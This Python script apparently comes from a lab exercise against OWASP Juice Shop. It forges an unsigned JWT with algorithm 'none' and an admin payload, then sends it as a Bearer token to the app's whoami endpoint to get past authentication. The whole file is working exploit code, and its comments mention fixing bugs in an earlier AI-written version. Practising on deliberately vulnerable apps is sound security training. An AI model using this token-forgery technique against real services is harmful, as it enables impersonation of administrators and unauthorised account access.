import json
import base64
import requests

# 1. The Target
url = "http://172.25.48.1:3000/rest/user/whoami"

# 2. The Header (Algorithm is "none")
header = {"alg": "none", "typ": "JWT"}

# 3. The Payload (Fixing the AI's Bug 2: Juice Shop needs the nested "data" structure)
payload = {
    "status": "success",
    "data": {
        "id": 1,
        "email": "admin@juice-sh.op"
    }
}
# 4. Encoding Function (Fixing the AI's Bug 1: Correct Base64 URL encoding)
def base64url_encode(data):
    # Convert dict to JSON string, then to bytes
    json_str = json.dumps(data).encode('utf-8')
    # Base64 encode the bytes, then decode back to a string
    b64_bytes = base64.urlsafe_b64encode(json_str)
    # Convert to string and REMOVE the '=' padding at the end
    b64_str = b64_bytes.decode('utf-8').rstrip("=")
    return b64_str

# 5. Encode both parts
encoded_header = base64url_encode(header)
encoded_payload = base64url_encode(payload)

# 6. Assemble the token (Header.Payload.EMPTY_SIGNATURE)
forged_token = f"{encoded_header}.{encoded_payload}."
print(f"[*] Forged Token:\n{forged_token}\n")

# 7. Send the request
headers = {
    "Authorization": f"Bearer {forged_token}"
}

print("[*] Sending request to server...")
response = requests.get(url, headers=headers)

print(f"[+] Status Code: {response.status_code}")
print(f"[+] Response:\n{response.text}")
